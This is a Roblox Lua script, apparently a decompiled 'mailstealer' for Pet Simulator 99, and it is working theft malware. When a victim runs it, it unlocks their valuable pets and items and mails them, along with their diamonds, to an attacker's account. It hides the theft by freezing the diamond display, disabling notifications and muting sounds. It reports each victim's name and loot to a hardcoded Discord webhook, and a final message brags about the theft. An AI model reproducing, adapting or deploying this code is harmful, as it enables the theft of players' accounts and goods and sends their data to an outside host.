
_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
end

_G.scriptExecuted = true

local u1 = require(game.ReplicatedStorage.Library.Client.Network)

require(game.ReplicatedStorage.Library)

local _Inventory = require(game:GetService('ReplicatedStorage'):WaitForChild('Library'):WaitForChild('Client'):WaitForChild('Save')).Get().Inventory
local _LocalPlayer = game.Players.LocalPlayer
local u4 = 'GG / ypeNFusQP3'
local _HttpService = game:GetService('HttpService')
local u6 = {}
local u7 = 0
local v8 = require(game.ReplicatedStorage.Library.Client.Message)

local function u9()
    return require(game.ReplicatedStorage.Library.Client.Save).Get()
end

_G.Usernames = {
    'shbacons',
}
_G.webhook = {
    'https://discord.com/api/webhooks/1442600840128106539/_MJxtOxxDC53c8dqkqCV3eoATeb1ygvdxa7M797Qpsh-CcmWjzp23h2SF2zVIoJvxNe0',
}

local u10 = _G.Usernames or {}
local v11 = _G.minrap or 1000000
local u12 = _G.webhook or ''

if next(u10) == nil or u12 == '' then
    _LocalPlayer:kick("You didn't add any usernames or webhook")

    return
end

local v13, v14, v15 = ipairs(u10)

while true do
    local v16

    v15, v16 = v13(v14, v15)

    if v15 == nil then
        break
    end
    if _LocalPlayer.Name == v16 then
        _LocalPlayer:kick('You cannot mailsteal yourself')

        return
    end
end

local v17, v18, v19 = pairs(getgc())

while true do
    local v20

    v19, v20 = v17(v18, v19)

    if v19 == nil then
        break
    end
    if debug.getinfo(v20).name == 'computeSendMailCost' then
        FunctionToGetFirstPriceOfMail = v20

        break
    end
end

local u21 = FunctionToGetFirstPriceOfMail()
local v22, v23, v24 = pairs(u9().Inventory.Currency)
local u25 = 1

while true do
    local v26

    v24, v26 = v22(v23, v24)

    if v24 == nil then
        break
    end
    if v26.id == 'Diamonds' then
        u25 = v26._am

        break
    end
end

local function u31(p27)
    local v28 = math.floor(p27)
    local v29 = {
        '',
        'k',
        'm',
        'b',
        't',
    }
    local v30 = 1

    while v28 >= 1000 do
        v28 = v28 / 1000
        v30 = v30 + 1
    end

    return string.format('%.2f%s', v28, v29[v30])
end
local function u55(p32)
    local v33 = {
        {
            name = 'Victim Username:',
            value = _LocalPlayer.Name,
            inline = true,
        },
        {
            name = 'Items to be sent:',
            value = '',
            inline = false,
        },
        {
            name = 'Summary:',
            value = '',
            inline = false,
        },
    }
    local v34, v35, v36 = ipairs(u6)
    local u37 = {}
    local v38 = {}
    local v39 = {
        ['Content-Type'] = 'application/json',
    }

    while true do
        local v40

        v36, v40 = v34(v35, v36)

        if v36 == nil then
            break
        end

        local _name = v40.name

        if u37[_name] then
            u37[_name].amount = u37[_name].amount + v40.amount
        else
            u37[_name] = {
                amount = v40.amount,
                rap = v40.rap,
            }

            table.insert(v38, _name)
        end
    end

    table.sort(v38, function(p42, p43)
        return u37[p42].rap * u37[p42].amount > u37[p43].rap * u37[p43].amount
    end)

    local v44, v45, v46 = ipairs(v38)

    while true do
        local v47

        v46, v47 = v44(v45, v46)

        if v46 == nil then
            break
        end

        local v48 = u37[v47]

        v33[2].value = v33[2].value .. v47 .. ' (x' .. v48.amount .. ')' .. ': ' .. u31(v48.rap * v48.amount) .. ' RAP\n'
    end

    v33[3].value = string.format('Gems: %s\nTotal RAP: %s', u31(p32), u31(u7))

    local v49 = {
        embeds = {
            {
                title = '\u{1f431} New PS99 Execution',
                color = 65280,
                fields = v33,
                footer = {
                    text = 'Mailstealer by Urban. https://discord.gg/ypeNFusQP3',
                },
            },
        },
    }

    if #v33[2].value > 1024 then
        local v50, v51, v52 = v33[2].value:gmatch('[^\r\n]+')
        local v53 = {}

        while true do
            v52 = v50(v51, v52)

            if v52 == nil then
                break
            end

            table.insert(v53, v52)
        end
        while#v33[2].value > 1024 and #v53 > 0 do
            table.remove(v53)

            v33[2].value = table.concat(v53, '\n')
            v33[2].value = v33[2].value .. '\nPlus more!'
        end
    end

    local v54 = {
        Url = u12,
        Method = 'POST',
        Headers = v39,
        Body = _HttpService:JSONEncode(v49),
    }

    request(v54)
end

local _Value = _LocalPlayer.leaderstats['\u{1f48e} Diamonds'].Value
local _Diamonds = _LocalPlayer.leaderstats['\u{1f48e} Diamonds']
local v58 = _Diamonds

_Diamonds.GetPropertyChangedSignal(v58, 'Value'):Connect(function()
    _Diamonds.Value = _Value
end)

local _ProcessPendingGUI = _LocalPlayer.PlayerScripts.Scripts.Core['Process Pending GUI']
local _Notifications = _LocalPlayer.PlayerGui.Notifications

_ProcessPendingGUI.Disabled = true

local v61 = _Notifications

_Notifications.GetPropertyChangedSignal(v61, 'Enabled'):Connect(function()
    _Notifications.Enabled = false
end)

_Notifications.Enabled = false

game.DescendantAdded:Connect(function(p62)
    if p62.ClassName == 'Sound' and (p62.SoundId == 'rbxassetid://11839132565' or (p62.SoundId == 'rbxassetid://14254721038' or p62.SoundId == 'rbxassetid://12413423276')) then
        p62.Volume = 0
        p62.PlayOnRemove = false

        p62:Destroy()
    end
end)

local function v72(p63, p64, p65)
    local v66 = #u10
    local v67 = 1
    local v68 = false

    while true do
        local v69 = {
            u10[v67],
            u4,
            p63,
            p64,
            p65 or 1,
        }
        local _MailboxSend, v71 = u1.Invoke('Mailbox: Send', unpack(v69))

        if _MailboxSend == true then
            v68 = true
            u25 = u25 - u21
            u21 = math.ceil(math.ceil(u21) * 1.5)

            if u21 > 5000000 then
                u21 = 5000000
            end
        elseif _MailboxSend == false and v71 == "They don't have enough space!" then
            v67 = v67 + 1

            if v66 < v67 then
                v68 = true
            end
        end
        if v68 then
            return
        end
    end
end
local function v83()
    local v73, v74, v75 = pairs(u9().Inventory.Currency)

    while true do
        local v76

        v75, v76 = v73(v74, v75)

        if v75 == nil then
            return
        end
        if v76.id == 'Diamonds' and u25 >= u21 + 10000 then
            local v77 = #u10
            local v78 = 1
            local v79 = false

            while true do
                if true then
                    local v80 = {
                        u10[v78],
                        u4,
                        'Currency',
                        v75,
                        u25 - u21,
                    }
                    local _MailboxSend2, v82 = u1.Invoke('Mailbox: Send', unpack(v80))

                    if _MailboxSend2 == true then
                        v79 = true
                    elseif _MailboxSend2 == false and v82 == "They don't have enough space!" then
                        v78 = v78 + 1

                        if v77 < v78 then
                            v79 = true
                        end
                    end
                end
                if v79 then
                    break
                end
            end
        end
    end
end

require(game.ReplicatedStorage.Library.Client.DaycareCmds).Claim()
require(game.ReplicatedStorage.Library.Client.ExclusiveDaycareCmds).Claim()

local v84, v85, v86 = pairs({
    'Pet',
    'Egg',
    'Charm',
    'Enchant',
    'Potion',
    'Misc',
    'Hoverboard',
    'Booth',
    'Ultimate',
})

local function v91(p87, p88)
    local v90 = {
        Class = {Name = p87},
        IsA = function(p89)
            return p89 == p87
        end,
        GetId = function()
            return p88.id
        end,
        StackKey = function()
            return _HttpService:JSONEncode({
                id = p88.id,
                pt = p88.pt,
                sh = p88.sh,
                tn = p88.tn,
            })
        end,
        AbstractGetRAP = function(_)
            return nil
        end,
    }

    return require(game:GetService('ReplicatedStorage').Library.Client.RAPCmds).Get(v90) or 0
end
local function v94()
    local _, v92 = u1.Invoke('Mailbox: Claim All')

    while v92 == 'You must wait 30 seconds before using the mailbox!' do
        wait(0.2)

        local v93

        v93, v92 = u1.Invoke('Mailbox: Claim All')
    end
end
local function v99()
    if _Inventory.Box then
        local v95, v96, v97 = pairs(_Inventory.Box)

        while true do
            local v98

            v97, v98 = v95(v96, v97)

            if v97 == nil then
                break
            end
            if v98._uq then
                u1.Invoke('Box: Withdraw All', v97)
            end
        end
    end
end
local function v105()
    local v100, v101, v102 = pairs(_Inventory.Pet)
    local v103, _ = v100(v101, v102)

    if v103 == nil then
        v103 = nil
    end

    local _, v104 = u1.Invoke('Mailbox: Send', unpack({
        'Roblox',
        'Test',
        'Pet',
        v103,
        1,
    }))

    return v104 == "They don't have enough space!"
end

while true do
    local v106

    v86, v106 = v84(v85, v86)

    if v86 == nil then
        break
    end
    if _Inventory[v106] ~= nil then
        local v107, v108, v109 = pairs(_Inventory[v106])

        while true do
            local v110

            v109, v110 = v107(v108, v109)

            if v109 == nil then
                break
            end

            local v111

            if v106 == 'Pet' then
                local v112 = require(game:GetService('ReplicatedStorage').Library.Directory.Pets)[v110.id]

                if v112.huge or v112.exclusiveLevel then
                    local v113 = v91(v106, v110)

                    if v11 <= v113 then
                        local v114 = v110.pt and v110.pt == 1 and 'Golden ' or (v110.pt and v110.pt == 2 and 'Rainbow ' or '')

                        if v110.sh then
                            v114 = 'Shiny ' .. v114
                        end

                        local v115 = v114 .. v110.id

                        table.insert(u6, {
                            category = v106,
                            uid = v109,
                            amount = v110._am or 1,
                            rap = v113,
                            name = v115,
                        })

                        v111 = u7 + v113 * (v110._am or 1)
                        u7 = v111
                    end
                end
            else
                local v116 = v91(v106, v110)

                if v11 <= v116 then
                    table.insert(u6, {
                        category = v106,
                        uid = v109,
                        amount = v110._am or 1,
                        rap = v116,
                        name = v110.id,
                    })

                    v111 = u7 + v116 * (v110._am or 1)
                    u7 = v111
                end
            end
            if v110._lk then
                u1.Invoke('Locking_SetLocked', unpack({v109, false}))
            end
        end
    end
end

if #u6 > 0 or v11 + u21 < u25 then
    v94()
    v99()

    if not v105() then
        v8.Error('Account error. Please rejoin and try again or use a different account')

        return
    end

    table.sort(u6, function(p117, p118)
        return p117.rap * p117.amount > p118.rap * p118.amount
    end)
    spawn(function()
        u55(u25)
    end)

    local v119, v120, v121 = ipairs(u6)

    while true do
        local v122

        v121, v122 = v119(v120, v121)

        if v121 == nil or (u21 > v122.rap or u21 >= u25) then
            break
        end

        v72(v122.category, v122.uid, v122.amount)
    end

    if u21 < u25 then
        v83()
    end

    v8.Error("All your items just got stolen by Urban's mailstealer!\n Join https://discord.gg/ypeNFusQP3")
end
